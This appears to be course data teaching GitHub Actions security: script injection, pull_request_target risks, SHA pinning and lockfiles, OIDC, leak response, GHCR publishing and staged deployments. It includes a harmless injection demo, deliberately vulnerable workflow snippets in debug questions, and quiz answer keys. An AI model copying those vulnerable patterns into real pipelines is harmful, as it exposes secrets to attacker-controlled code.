- **pull_request** runs the PR's code with a read-only token and no secrets for forks. This is the safe default for CI.
- **pull_request_target** runs in the context of the **base** repository, with a token that can have write access and with access to secrets. The workflow file, and any checkout that sets no \`ref\`, come from that repository's **default branch**, not from the pull request or the branch it targets. The event exists for tasks such as labelling PRs that never execute the PR's code. If a \`pull_request_target\` workflow checks out the PR head and runs \`npm install\` or a test script, the attacker's code runs with your secrets. Since v7, \`actions/checkout\` refuses to check out a fork's pull request code under this trigger and under \`workflow_run\`, unless you set \`allow-unsafe-pr-checkout: true\`. Treat that input as a warning sign in review. The guard covers only this action: a \`run\` step that fetches the PR with \`git\` or \`gh\` is just as dangerous. GitHub's guidance is to allow this event only when it is necessary, and not to check out, build or run code from an untrusted pull request with access to secrets or a privileged token. In public repositories, GitHub's default event policy **blocks** this event, so a new workflow that uses it may never start.
- **workflow_run** starts a privileged workflow after another finishes. Artifacts it downloads from an untrusted run are untrusted input too.

## Misconception: "our repository is private, so injection can't happen"

Private repositories reduce who can open pull requests, but injection also arrives through branch names, commit messages and issue titles written by anyone with access, including a compromised account or a malicious dependency that creates a branch. Write workflows as if every outside value were hostile; it costs nothing.

## Try it: see the substitution attack safely

This reproduces what the runner does, using a harmless payload in a sandbox:

\`\`\`bash
TITLE='fix"; echo INJECTED; echo "'
script=$(printf 'echo "PR title: %s"' "$TITLE")
bash -c "$script"
echo "---"
TITLE="$TITLE" bash -c 'echo "PR title: $TITLE"'
# Output:
# PR title: fix
# INJECTED
#
# ---
# PR title: fix"; echo INJECTED; echo "
\`\`\`

The first command builds the script by text substitution, as \`\${{ }}\` does, and the payload runs. The second passes the title as an environment variable, and it is printed as plain text.`,
          keyTerms: [
            { term: "Script injection", definition: "Untrusted text interpolated into a script and executed as code." },
            { term: "pull_request_target", definition: "Trigger that runs in the base repository's context with possible write token and secrets; never run PR code in it." },
            { term: "Intermediate environment variable", definition: "Passing an untrusted expression via env so the shell treats it as data." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Detect injectable run steps",
            prompt: "Write `injectableSteps(steps)`. Each step is `{ name, run }` (`run` may be missing). Find every `${{ ... }}` expression inside `run`. An expression is **untrusted** if, after trimming, it contains `github.head_ref`, or it starts with `github.event.` and its last dotted segment is one of: `title`, `body`, `message`, `name`, `email`, `label`, `ref`, `default_branch`, `page_name`. Return the names of steps containing at least one untrusted expression, in order.",
            starter: "const UNTRUSTED_ENDINGS = [\"title\", \"body\", \"message\", \"name\", \"email\", \"label\", \"ref\", \"default_branch\", \"page_name\"];\n\nfunction injectableSteps(steps) {\n  return [];\n}",
            solution: "const UNTRUSTED_ENDINGS = [\"title\", \"body\", \"message\", \"name\", \"email\", \"label\", \"ref\", \"default_branch\", \"page_name\"];\n\nfunction expressions(text) {\n  const found = [];\n  let i = text.indexOf(\"${{\");\n  while (i !== -1) {\n    const end = text.indexOf(\"}}\", i);\n    if (end === -1) break;\n    found.push(text.slice(i + 3, end).trim());\n    i = text.indexOf(\"${{\", end);\n  }\n  return found;\n}\n\nfunction isUntrusted(expr) {\n  if (expr.includes(\"github.head_ref\")) return true;\n  if (!expr.startsWith(\"github.event.\")) return false;\n  const parts = expr.split(\".\");\n  return UNTRUSTED_ENDINGS.includes(parts[parts.length - 1]);\n}\n\nfunction injectableSteps(steps) {\n  return steps.filter((s) => s.run && expressions(s.run).some(isUntrusted)).map((s) => s.name);\n}",
            tests: [
              { name: "PR title in run is flagged", check: "JSON.stringify(injectableSteps([{ name: 'greet', run: 'echo \"${{ github.event.pull_request.title }}\"' }])) === JSON.stringify(['greet'])" },
              { name: "env indirection is safe", check: "injectableSteps([{ name: 'greet', run: 'echo \"$TITLE\"' }]).length === 0" },
              { name: "numbers and SHAs are fine", check: "injectableSteps([{ name: 'n', run: 'echo ${{ github.event.pull_request.number }} ${{ github.sha }}' }]).length === 0" },
              { name: "head_ref and commit messages are flagged", check: "JSON.stringify(injectableSteps([{ name: 'a', run: 'git switch ${{ github.head_ref }}' }, { name: 'b', run: 'echo ok' }, { name: 'c', run: 'echo \"${{ github.event.head_commit.message }}\"' }])) === JSON.stringify(['a', 'c'])" },
              { name: "every expression in a step is checked", check: "JSON.stringify(injectableSteps([{ name: 'two', run: 'echo ${{ github.sha }} ${{ github.event.issue.title }}' }])) === JSON.stringify(['two'])" },
              { name: "text outside an expression is ignored", check: "injectableSteps([{ name: 'note', run: '# never put github.head_ref or github.event.issue.title here' }]).length === 0" },
              { name: "all the listed endings are flagged", check: "['pull_request.body', 'head_commit.author.name', 'head_commit.author.email', 'pull_request.head.label', 'pull_request.head.ref', 'pull_request.head.repo.default_branch', 'pages.page_name'].every((e) => injectableSteps([{ name: 's', run: 'echo ${{ github.event.' + e + ' }}' }]).length === 1)" },
              { name: "only github.event values are matched by their ending", check: "injectableSteps([{ name: 's', run: 'echo ${{ inputs.title }}' }]).length === 0" },
              { name: "spaces inside the braces are optional", check: "injectableSteps([{ name: 's', run: 'echo ${{github.event.issue.title}}' }]).length === 1" },
              { name: "uses steps without run are ignored", check: "injectableSteps([{ name: 'checkout' }]).length === 0" },
            ],
            hints: ["Use indexOf to find each \"${{\" and the next \"}}\" after it.", "Split the expression on dots and look at the last part."],
          },
          check: [
            {
              type: "debug",
              prompt: "Which line makes this workflow vulnerable to script injection?",
              language: "text",
              code: "on: issues\npermissions:\n  issues: write\njobs:\n  triage:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo \"New issue - ${{ github.event.issue.title }}\"",
              answerLine: 8,
              fix: "      - env:\n          ISSUE_TITLE: ${{ github.event.issue.title }}\n        run: echo \"New issue - $ISSUE_TITLE\"",
              explain: "The issue title is attacker-controlled text substituted directly into the script. Pass it through an environment variable and quote the variable.",
            },
            {
              type: "scenario",
              scenario: "To post test coverage on fork PRs, a maintainer switches a workflow to `pull_request_target`, adds `ref: ${{ github.event.pull_request.head.sha }}` and `allow-unsafe-pr-checkout: true` to `actions/checkout@v7`, and runs `npm ci && npm test` with a secret available.",
              prompt: "What is the main risk?",
              options: [
                "Coverage numbers will be calculated for the base branch instead",
                "The fork's install scripts and tests run with your secrets",
                "The checkout step will refuse the fork's commit and fail the run",
                "Tests run twice, once for pull_request and once for the target",
              ],
              answer: 1,
              feedback: [
                "Checking out the head SHA does test the PR's code; that is precisely the danger.",
                "Correct. Install scripts and tests from the fork execute in a privileged context.",
                "Checkout v7 refuses by default, but allow-unsafe-pr-checkout: true turns that protection off.",
                "Only the triggers you list run; nothing runs twice automatically.",
              ],
              explain: "Never run untrusted PR code under pull_request_target. Use pull_request for tests, and a separate, code-free privileged step if needed.",
            },
          ],
          takeaways: [
            "${{ }} is substituted into scripts before the shell runs, so untrusted values become code.",
            "Pass outside-controlled values through env and quote the variable in the script.",
            "Use pull_request for testing PR code; never run PR code under pull_request_target or with secrets.",
          ],
          resources: [
            { title: "GitHub Docs: Script injections", url: "https://docs.github.com/en/actions/concepts/security/script-injections", note: "How injection works and which inputs are untrusted" },
            { title: "GitHub Docs: Secure use reference", url: "https://docs.github.com/en/actions/reference/security/secure-use", note: "Mitigations for injection and risky triggers" },
          ],
        },
        {
          id: "supply-chain-oidc-and-leaks",
          title: "Pinning actions, OIDC credentials and responding to leaks",
          objectives: [
            "Fix action versions with a workflow lockfile or full commit SHAs, and audit unpinned references",
            "Explain how OIDC replaces long-lived cloud keys in a workflow",
            "Respond to a leaked secret in the right order",
          ],
          body: `Every \`uses:\` line runs someone else's code with your token and secrets. This lesson tightens the three remaining gaps: mutable action references, long-lived cloud keys, and slow leak response.

## Tags move; commit SHAs do not

\`actions/checkout@v7\` refers to a Git **tag**, and tags can be moved to point at different code. Usually that is how maintainers ship fixes. If the maintainer's account or repository is compromised, it can also ship malware to everyone using the tag. In March 2025 this happened to the widely used \`tj-actions/changed-files\` action: its version tags were moved to a malicious commit that printed CI secrets into workflow logs. Workflows pinned to a full commit SHA kept running the old, safe code.

GitHub's strongest protection against this is a **workflow dependency lockfile**, generally available since October 2026. \`gh actions-lock\`, an extension for the GitHub CLI, generates \`.github/workflows/actions.lock\`. The file records the exact commit of every action your workflows use, including the actions that those actions use. When a workflow runs, GitHub runs the recorded commit and checks that it still comes from the same source repository. Your \`uses:\` lines can keep readable tags. Commit the file, review every change to it, and never edit it by hand.

Where you cannot adopt a lockfile, pin each action to a full-length (40-character) commit SHA. Inside a \`uses:\` line, that is the only kind of reference that cannot move:

\`\`\`yaml
steps:
  - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567 # v7 (example SHA)
  - uses: ./.github/actions/setup-project
\`\`\`

The SHA above is a placeholder; copy real SHAs from each action's release page, from the action's own repository rather than a fork. Keep the version comment so humans and Dependabot know what it is. Local actions (\`./...\`) come from your own repository and are already pinned by your commit. Container actions referenced with \`docker://\` should use an image **digest** (\`@sha256:...\`) for the same reason. Rely on a plain tag only if you trust the action's creator, and accept that it can still move.

A lockfile does not cover calls to reusable workflows (\`uses:\` at the job level), so pin those to a full SHA either way. Organisations can require lockfiles or SHA pinning, and allow-list actions, in their settings.

## OIDC: no stored cloud keys

The traditional way to deploy to a cloud provider is to store a long-lived access key as a secret. It never expires, works from anywhere, and is hard to rotate. **OpenID Connect (OIDC)** replaces it:

1. The job requests a signed identity token from GitHub. It needs \`permissions: id-token: write\`.
2. The token states who is asking, in claims such as these (illustrative values):

\`\`\`json
{
  "iss": "https://token.actions.githubusercontent.com",
  "sub": "repo:example-org@123456/todo-api@456789:environment:production",
  "aud": "https://cloud.example.com",
  "ref": "refs/heads/main",
  "repository": "example-org/todo-api"
}
\`\`\`

3. You configure the cloud provider, once, to trust tokens from that issuer **only** when \`sub\` matches, for example this repository's \`production\` environment. The numbers in \`sub\` are the owner ID and the repository ID. Repositories on GitHub.com created after 15 July 2026 use this form by default, so that someone who later takes over an old name cannot match your rule. Older repositories may still send the form without IDs, \`repo:example-org/todo-api:environment:production\`. Write the rule for the form your repository really sends.
4. The provider exchanges the token for credentials that expire within minutes to hours.

Nothing long-lived is stored in GitHub. A stolen token is useless after it expires and only works for the role you allowed. The provider-specific login action and role names come from your cloud provider's documentation; the cloud deployment course goes deeper.

## Secret scanning and push protection

GitHub **secret scanning** detects known token formats committed to repositories, and **push protection** blocks a push that contains one before it lands. Enable both where available. They catch the most common leak: a key pasted into a config file.

## When a secret leaks: the order matters

1. **Revoke or rotate the credential first**, at the service that issued it. Until then, anyone who saw it can use it. Deleting the commit does not help: clones, forks, caches and logs may already have it.
2. **Check for misuse** in the provider's audit or access logs for the exposure window.
3. **Replace** it with a new secret stored properly, preferably short-lived or OIDC-based.
4. **Clean up** the repository or logs where it appeared, and add prevention (push protection, masking, review of what printed it).

## Misconception: "if I force-push the commit away quickly, the secret is safe"

Bots scan public pushes within seconds, and a rewritten history does not reach existing clones. Treat any exposed secret as compromised and rotate it.

## Try it: find unpinned references

\`\`\`bash
cd "$(mktemp -d)" && mkdir -p .github/workflows
printf 'steps:\\n  - uses: actions/checkout@v7.0.1\\n  - uses: ./.github/actions/setup-project\\n  - uses: actions/setup-node@0123456789abcdef0123456789abcdef01234567 # v7\\n  - uses: example-org/deploy-action@main\\n' > .github/workflows/audit.yml
grep -rn 'uses:' .github --include='*.yml' --include='*.yaml' | grep -vE "@[0-9a-f]{40}|@sha256:[0-9a-f]{64}|uses: *['\\"]?\\./"
# Output:
# .github/workflows/audit.yml:2:  - uses: actions/checkout@v7.0.1
# .github/workflows/audit.yml:5:  - uses: example-org/deploy-action@main
\`\`\`

The first \`grep\` lists every \`uses:\` line in your workflows and in the composite actions under \`.github\`. The second drops the ones that are fixed to a SHA or digest, or are local. Searching for what is **not** pinned means an unusual tag or branch name cannot slip through. In a repository with a lockfile, a tag listed here is fine if the lockfile covers that workflow. Branch references such as \`@main\` are the worst case: they change with every commit upstream.`,
          keyTerms: [
            { term: "SHA pinning", definition: "Referencing an action by its full 40-character commit SHA so the code cannot change underneath you." },
            { term: "Workflow lockfile", definition: "The generated file .github/workflows/actions.lock, which records the exact commit of every action your workflows use." },
            { term: "OIDC token", definition: "A short-lived signed identity token a job can exchange for cloud credentials." },
            { term: "Push protection", definition: "Secret scanning feature that blocks pushes containing detected secrets." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Audit action references",
            prompt: "This audit is for a repository that has no workflow lockfile. Write `unpinned(refs)` returning the references that are **not** immutably pinned, in order. A reference is pinned if it is:\n\n- a local action starting with `./`, or\n- `docker://...` containing `@sha256:` followed by exactly 64 lowercase hex characters, or\n- any other reference whose part after the last `@` is exactly 40 lowercase hex characters.\n\nAnything else (tags, branches, missing `@`) is unpinned.",
            starter: "function isHex(text, length) {\n  if (text.length !== length) return false;\n  for (const ch of text) if (!\"0123456789abcdef\".includes(ch)) return false;\n  return true;\n}\n\nfunction unpinned(refs) {\n  return [];\n}",
            solution: "function isHex(text, length) {\n  if (text.length !== length) return false;\n  for (const ch of text) if (!\"0123456789abcdef\".includes(ch)) return false;\n  return true;\n}\n\nfunction isPinned(ref) {\n  if (ref.startsWith(\"./\")) return true;\n  if (ref.startsWith(\"docker://\")) {\n    const at = ref.indexOf(\"@sha256:\");\n    return at !== -1 && isHex(ref.slice(at + 8), 64);\n  }\n  const at = ref.lastIndexOf(\"@\");\n  return at !== -1 && isHex(ref.slice(at + 1), 40);\n}\n\nfunction unpinned(refs) {\n  return refs.filter((r) => !isPinned(r));\n}",
            tests: [
              { name: "tags and branches are unpinned", check: "JSON.stringify(unpinned(['actions/checkout@v7', 'example-org/deploy@main'])) === JSON.stringify(['actions/checkout@v7', 'example-org/deploy@main'])" },
              { name: "full SHA is pinned", check: "unpinned(['actions/checkout@0123456789abcdef0123456789abcdef01234567']).length === 0" },
              { name: "short SHA is not enough", check: "unpinned(['actions/checkout@0123456']).length === 1" },
              { name: "40 characters that are not hex are not a SHA", check: "unpinned(['example-org/deploy@' + 'z'.repeat(40)]).length === 1" },
              { name: "capital letters are not accepted in a SHA", check: "unpinned(['example-org/deploy@' + 'A'.repeat(40)]).length === 1" },
              { name: "local actions are pinned", check: "unpinned(['./.github/actions/setup-project']).length === 0" },
              { name: "docker digests", check: "JSON.stringify(unpinned(['docker://alpine:3.20', 'docker://alpine@sha256:' + 'a'.repeat(64)])) === JSON.stringify(['docker://alpine:3.20'])" },
              { name: "a shortened digest is not enough", check: "unpinned(['docker://alpine@sha256:abc123']).length === 1" },
              { name: "reusable workflow references", check: "unpinned(['example-org/shared/.github/workflows/ci.yml@' + 'b'.repeat(40), 'example-org/shared/.github/workflows/ci.yml@v1']).length === 1" },
            ],
            hints: ["Handle the ./ and docker:// cases first.", "Use lastIndexOf(\"@\") and check the remainder with isHex(text, 40)."],
          },
          check: [
            {
              type: "order",
              prompt: "You discover a cloud access key was committed to a public repository an hour ago. Put the response in order.",
              items: [
                "Revoke the exposed key at the provider",
                "Check the provider's logs for use of the key before you revoked it",
                "Create a replacement, preferably OIDC-based, limited in the light of what the logs showed",
                "With the replacement working, clean the old key out of the repository and add push protection",
              ],
              explain: "Revocation stops misuse immediately; investigation, replacement and clean-up follow. Removing the commit first does nothing for copies already taken.",
            },
            {
              type: "single",
              prompt: "What does a workflow need before it can request an OIDC token from GitHub?",
              options: [
                "A secret named OIDC_TOKEN created in the repository",
                "`permissions: id-token: write` for the job or workflow",
                "A self-hosted runner registered with the cloud provider",
                "`permissions: contents: write` so the token can be signed",
              ],
              answer: 1,
              feedback: [
                "The point of OIDC is that no stored secret is needed.",
                "Correct. The id-token: write permission lets the job request a signed token.",
                "OIDC works on GitHub-hosted runners.",
                "contents controls repository access, not identity tokens.",
              ],
              explain: "Grant id-token: write and configure the cloud provider to trust tokens whose claims match your repository and environment.",
            },
          ],
          takeaways: [
            "Fix third-party actions to exact commits with a workflow lockfile, or with full SHAs and version comments, and let Dependabot update them.",
            "OIDC swaps a signed, short-lived identity token for temporary cloud credentials; no long-lived key is stored.",
            "After a leak, revoke first, then investigate, replace and prevent.",
          ],
          resources: [
            { title: "GitHub Docs: Workflow dependency lockfiles", url: "https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles", note: "What actions.lock records and how it compares with SHA pinning" },
            { title: "GitHub Docs: OpenID Connect", url: "https://docs.github.com/en/actions/concepts/security/openid-connect", note: "How OIDC works with GitHub Actions" },
            { title: "GitHub Docs: About secret scanning", url: "https://docs.github.com/en/code-security/secret-scanning/introduction/about-secret-scanning", note: "Detection and push protection" },
          ],
        },
      ],
      assessment: {
        passMark: 0.7,
        questions: [
          {
            type: "scenario",
            scenario: "A workflow has no `permissions` key. It runs a third-party linting action pinned to `@v3`. The repository was created years ago and its token default is read and write.",
            prompt: "Which change reduces the risk most directly?",
            options: [
              "Re-run the workflow less often so the token is exposed for less time",
              "Set `permissions: contents: read` and pin the action's SHA",
              "Move the linter into a reusable workflow kept in the same repository",
              "Store the GITHUB_TOKEN as a repository secret so it is encrypted at rest",
            ],
            answer: 1,
            feedback: [
              "Fewer runs leave the same excessive access on every run.",
              "Correct. Least privilege limits what compromised code can do, and pinning stops the code changing underneath you.",
              "Moving the code does not reduce its permissions or pin it.",
              "The token is created automatically; storing it as a secret adds nothing.",
            ],
            explain: "Declare minimal permissions and pin third-party code to immutable SHAs.",
          },
          {
            type: "code",
            prompt: "Complete the safe version of this step so the branch name is treated as data.",
            language: "text",
            code: "- env:\n    BRANCH: ${{ github.head_ref }}\n  run: echo \"Testing branch ____\"",
            accept: ["$BRANCH", "${BRANCH}"],
            explain: "Read the value through the environment variable, quoted, so the shell never parses it as code.",
          },
          {
            type: "multi",
            prompt: "Which values should be treated as untrusted input in a run step? Select all that apply.",
            options: [
              "github.event.pull_request.title",
              "github.head_ref",
              "github.event.head_commit.message",
              "github.run_id",
              "github.repository_id",
            ],
            answers: [0, 1, 2],
            feedback: [
              "Correct. Anyone opening a PR chooses the title.",
              "Correct. Branch names are chosen by whoever creates the branch.",
              "Correct. Commit messages are written by the committer.",
              "The run ID is a number GitHub generates.",
              "GitHub assigns this number. Nobody opening a PR can choose it.",
            ],
            explain: "Titles, bodies, branch names and commit messages are attacker-controllable; IDs generated by GitHub are not.",
          },
          {
            type: "single",
            prompt: "A deploy token must be available only to the production deployment job, after a reviewer approves it. Where should it be stored?",
            options: [
              "As an organisation secret shared with all repositories",
              "As a secret on the production environment",
              "As a repository variable read with vars",
              "Directly in the workflow file, base64-encoded",
            ],
            answer: 1,
            feedback: [
              "Organisation secrets are readable by every job in every repository they are shared with.",
              "Correct. Environment secrets are released only to jobs referencing the environment, after protection rules pass.",
              "Variables are plain text and not masked.",
              "Base64 is encoding, not encryption, and the file is visible to everyone with read access.",
            ],
            explain: "Environment secrets combine scoping and approval gates.",
          },
          {
            type: "debug",
            prompt: "This workflow labels PRs and needs write access. Click the line that creates a serious vulnerability.",
            language: "text",
            code: "on: pull_request_target\npermissions:\n  contents: read\n  pull-requests: write\njobs:\n  label:\n    runs-on: ubuntu-latest\n    env:\n      GH_TOKEN: ${{ github.token }}\n      PR: ${{ github.event.pull_request.number }}\n    steps:\n      - uses: actions/checkout@v7\n      - run: gh pr checkout \"$PR\" && npm ci && npm run label",
            answerLine: 13,
            fix: "      - run: gh pr edit \"$PR\" --add-label needs-triage",
            explain: "The checkout step fetches the trusted default branch. The run step then switches to the PR's code, and npm ci executes it with a write token. The guard in checkout v7 does not cover commands in a run step. Label using event data, without running PR code.",
          },
          {
            type: "short",
            prompt: "Explain two advantages of OIDC over storing a long-lived cloud access key as a repository secret.",
            modelAnswer: "With OIDC nothing long-lived is stored in GitHub: the job gets a signed identity token and exchanges it for credentials that expire quickly, so a leak has a short useful life. The cloud provider's trust policy can restrict access to a specific repository, branch or environment through the token's claims, which a static key cannot do, and there is no key to rotate.",
            keyPoints: ["No long-lived secret stored", "Credentials are short-lived", "Access can be restricted by claims such as repository and environment"],
          },
        ],
      },
    },
    {
      id: "delivery-and-troubleshooting",
      title: "Delivery, deployment and troubleshooting",
      summary: "Publish container images to GHCR, deploy through environments with approvals, automate releases and GitHub Pages, plan rollbacks, and debug failed, flaky and slow runs.",
      lessons: [
        {
          id: "publishing-container-images",
          title: "Building and publishing container images to GHCR",
          objectives: [
            "Write a workflow that builds an image on every PR and pushes it only from main and tags",
            "Generate image tags from branches, pull requests, semver tags and commit SHAs",
            "Explain why deployments should reference an image digest",
          ],
          body: `If your app ships as a container, the pipeline's main artifact is an image in a registry. GitHub Container Registry (**GHCR**, \`ghcr.io\`) works with the token every job already has, so you need no extra credentials.

## The workflow

\`\`\`yaml
name: Container image
on:
  push:
    branches: [main]
    tags: ["v*.*.*"]
  pull_request:
    branches: [main]

permissions:
  contents: read

jobs:
  image:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v7
      - uses: docker/setup-buildx-action@v4
      - name: Log in to GHCR
        if: github.event_name != 'pull_request'
        uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: \${{ github.actor }}
          password: \${{ secrets.GITHUB_TOKEN }}
      - name: Compute tags and labels
        id: meta
        uses: docker/metadata-action@v6
        with:
          images: ghcr.io/example-org/todo-api
          tags: |
            type=ref,event=branch
            type=ref,event=pr
            type=semver,pattern={{version}}
            type=semver,pattern={{major}}.{{minor}}
            type=sha
          flavor: latest=false
      - name: Build and maybe push
        id: build
        uses: docker/build-push-action@v7
        with:
          context: .
          push: \${{ github.event_name != 'pull_request' }}
          tags: \${{ steps.meta.outputs.tags }}
          labels: \${{ steps.meta.outputs.labels }}
          cache-from: type=gha
          cache-to: type=gha,mode=max
      - run: echo "Image digest \${{ steps.build.outputs.digest }}" >> "$GITHUB_STEP_SUMMARY"
\`\`\`

Walk through the decisions:

- **Permissions**: \`packages: write\` lets the \`GITHUB_TOKEN\` push to GHCR. Only this job gets it.
- **Pull requests build but do not push.** Building proves the Dockerfile still works. Not pushing means a PR, including one from a fork, cannot put an image into your registry, and the login step is skipped because the token for fork PRs is read-only anyway.
- **metadata-action** turns the Git context into tags: a push to \`main\` gives \`main\` and \`sha-<short sha>\`; a tag \`v1.4.2\` gives \`1.4.2\`, \`1.4\` and the SHA tag; a PR build gets \`pr-<number>\` and a SHA tag, neither of them pushed. By default the action would also add \`latest\` to a stable version; \`flavor: latest=false\` turns that off, for the reason given below. Pre-release versions such as \`v2.0.0-rc.1\` only get the full version tag, so \`2.0\` never points at a release candidate.
- **Layer caching** with \`type=gha\` stores Docker build layers in the Actions cache, so unchanged layers are not rebuilt.
- Image names on GHCR must be **lowercase**. If your organisation name has capitals, lowercase it in the image name.

As elsewhere in this course, the action versions were current in December 2026; lock them or pin them to SHAs for production use.

## Tags are labels; digests are identity

\`1.4\` will move when \`1.4.3\` ships, and \`main\` moves on every merge. The **digest** (\`sha256:...\`) identifies the exact image bytes and never changes. Record it, as the last step does, and deploy by digest (\`ghcr.io/example-org/todo-api@sha256:...\`). That is "build once, promote the same artifact" from module 1, made concrete.

## Provenance and scanning

A registry tells you what an image contains only if you check. Two common additions are a vulnerability scan of the built image before it is pushed, failing the job on serious findings, and **artifact attestations**: GitHub's \`actions/attest\` action can record signed provenance stating which workflow and commit built the image. It needs \`attestations: write\` and \`id-token: write\` on the job, and anyone deploying can later verify the attestation before trusting the image.

## Misconception: "pushing \`latest\` is enough"

\`latest\` is just a tag that happens to be called latest. It tells you nothing about which commit is running, and two servers pulling it minutes apart can get different images. Use version and SHA tags for humans and digests for deployments.

## Try it

You do not need a registry to explore tagging. Use the exercise below to model the tag rules, then, if Docker is installed, build locally with a version tag: \`docker build -t todo-api:1.4.2 .\` and inspect the result with \`docker image inspect todo-api:1.4.2\`. Keep pushes for a throwaway repository you own.

New packages on GHCR are private by default and can be linked to the repository so that they inherit its access settings.`,
          keyTerms: [
            { term: "GHCR", definition: "GitHub Container Registry at ghcr.io, which accepts the GITHUB_TOKEN with packages: write." },
            { term: "Image digest", definition: "The sha256 content hash that uniquely and permanently identifies an image." },
            { term: "metadata-action", definition: "docker/metadata-action, which derives image tags and labels from the Git event." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Which tags does this build get?",
            prompt: "Write `imageTags(event)` returning `{ push, tags }` using these simplified rules (inspired by docker/metadata-action):\n\n- The short SHA tag is `\"sha-\"` + the first 7 characters of `event.sha`.\n- `{ type: \"branch\", name, sha }`: push is true; tags are the branch name with every `/` replaced by `-`, then the SHA tag.\n- `{ type: \"pr\", number, sha }`: push is false; tags are `[\"pr-\" + number]` (the real action adds a SHA tag here too).\n- `{ type: \"tag\", name, sha }` where name is `v` + a version: push is true. If the version contains `-` (a pre-release) the tags are `[version, shaTag]`. Otherwise they are `[version, major + \".\" + minor, shaTag]`.",
            starter: "function imageTags(event) {\n  return { push: false, tags: [] };\n}",
            solution: "function imageTags(event) {\n  const shaTag = \"sha-\" + event.sha.slice(0, 7);\n  if (event.type === \"pr\") return { push: false, tags: [\"pr-\" + event.number] };\n  if (event.type === \"branch\") return { push: true, tags: [event.name.split(\"/\").join(\"-\"), shaTag] };\n  const version = event.name.slice(1);\n  if (version.includes(\"-\")) return { push: true, tags: [version, shaTag] };\n  const parts = version.split(\".\");\n  return { push: true, tags: [version, parts[0] + \".\" + parts[1], shaTag] };\n}",
            tests: [
              { name: "main branch", check: "(r => r.push === true && JSON.stringify(r.tags) === JSON.stringify(['main', 'sha-3f1c9a0']))(imageTags({ type: 'branch', name: 'main', sha: '3f1c9a0e77b2' }))" },
              { name: "branch names are sanitised", check: "imageTags({ type: 'branch', name: 'release/2.0', sha: 'abcdef123456' }).tags[0] === 'release-2.0' && imageTags({ type: 'branch', name: 'fix/api/login', sha: 'abcdef123456' }).tags[0] === 'fix-api-login'" },
              { name: "pull requests do not push", check: "(r => r.push === false && JSON.stringify(r.tags) === JSON.stringify(['pr-42']))(imageTags({ type: 'pr', number: 42, sha: 'abcdef123456' }))" },
              { name: "stable version tag", check: "JSON.stringify(imageTags({ type: 'tag', name: 'v1.4.2', sha: '0011223344556677' }).tags) === JSON.stringify(['1.4.2', '1.4', 'sha-0011223'])" },
              { name: "any hyphenated suffix is a pre-release", check: "JSON.stringify(imageTags({ type: 'tag', name: 'v2.0.0-beta.1', sha: '9988776655' }).tags) === JSON.stringify(['2.0.0-beta.1', 'sha-9988776'])" },
              { name: "two-digit version parts", check: "JSON.stringify(imageTags({ type: 'tag', name: 'v10.12.3', sha: '0011223344556677' }).tags) === JSON.stringify(['10.12.3', '10.12', 'sha-0011223'])" },
              { name: "version tags are pushed", check: "imageTags({ type: 'tag', name: 'v1.4.2', sha: '0011223344556677' }).push === true && imageTags({ type: 'tag', name: 'v2.0.0-rc.1', sha: '9988776655' }).push === true" },
              { name: "pre-release skips major.minor", check: "JSON.stringify(imageTags({ type: 'tag', name: 'v2.0.0-rc.1', sha: '9988776655' }).tags) === JSON.stringify(['2.0.0-rc.1', 'sha-9988776'])" },
            ],
            hints: ["Compute the SHA tag once at the top.", "Strip the leading v with slice(1), then split on dots for major and minor."],
          },
          check: [
            {
              type: "scenario",
              scenario: "The image job fails on pushes to main with `denied: permission_denied: write_package`. The workflow sets `permissions: contents: read` at the top and nothing at job level.",
              prompt: "What is the fix?",
              options: [
                "Create a personal access token and store it as GHCR_TOKEN",
                "Add `packages: write` and `contents: read` to the image job",
                "Make the repository public so GHCR accepts pushes without auth",
                "Rename the image to use capital letters matching the organisation",
              ],
              answer: 1,
              feedback: [
                "That works but adds a long-lived credential; the built-in token is enough once it has the scope.",
                "Correct. The GITHUB_TOKEN needs packages: write to push to GHCR.",
                "Visibility does not remove the need for write permission to push.",
                "GHCR requires lowercase names; capitals would cause a different error.",
              ],
              explain: "Grant packages: write to the job that pushes, and keep it off every other job.",
            },
            {
              type: "single",
              prompt: "Why deploy `ghcr.io/example-org/todo-api@sha256:...` rather than `ghcr.io/example-org/todo-api:1.4`?",
              options: [
                "Digests download faster than tags because they skip authentication",
                "The digest always refers to the same image bytes, while 1.4 can move",
                "Tags stop working after 90 days unless they are pushed again",
                "Registries only allow pulling by tag from public repositories",
              ],
              answer: 1,
              feedback: [
                "Pull speed and authentication are the same either way.",
                "Correct. A digest is a content hash; the 1.4 tag moves with each patch release.",
                "Tags do not expire on a timer.",
                "Both tags and digests can be pulled from public and private packages.",
              ],
              explain: "Use tags for humans and digests for exact, reproducible deployments.",
            },
          ],
          takeaways: [
            "Grant packages: write only to the job that pushes, and build without pushing on pull requests.",
            "Derive tags from Git context with metadata-action; pre-releases should not move major.minor tags.",
            "Record and deploy image digests so every environment runs identical bytes.",
          ],
          resources: [
            { title: "GitHub Docs: Publishing Docker images", url: "https://docs.github.com/en/actions/tutorials/publish-packages/publish-docker-images", note: "Official GHCR publishing workflow" },
            { title: "docker/metadata-action", url: "https://github.com/docker/metadata-action", note: "Tag and label rules" },
          ],
        },
        {
          id: "environments-and-approvals",
          title: "Environments, protection rules and staged deployments",
          objectives: [
            "Design a staged deployment from staging to production with environments",
            "Configure required reviewers, wait timers and deployment branch rules",
            "Gate production on automated smoke tests and a human approval",
          ],
          body: `Continuous delivery needs a place where a person can say "yes, ship it", and a guarantee that production credentials are used only after they do. GitHub **environments** provide both.

## A staged pipeline

\`\`\`yaml
name: Deploy
on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    outputs:
      digest: \${{ steps.build.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - id: build
        shell: bash
        run: echo "digest=sha256:example-digest-from-the-image-job" >> "$GITHUB_OUTPUT"

  deploy-staging:
    needs: build
    runs-on: ubuntu-latest
    environment:
      name: staging
      url: https://staging.example.com
    concurrency:
      group: deploy-staging
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@v7
      - run: ./scripts/deploy.sh staging "$DIGEST"
        env:
          DIGEST: \${{ needs.build.outputs.digest }}
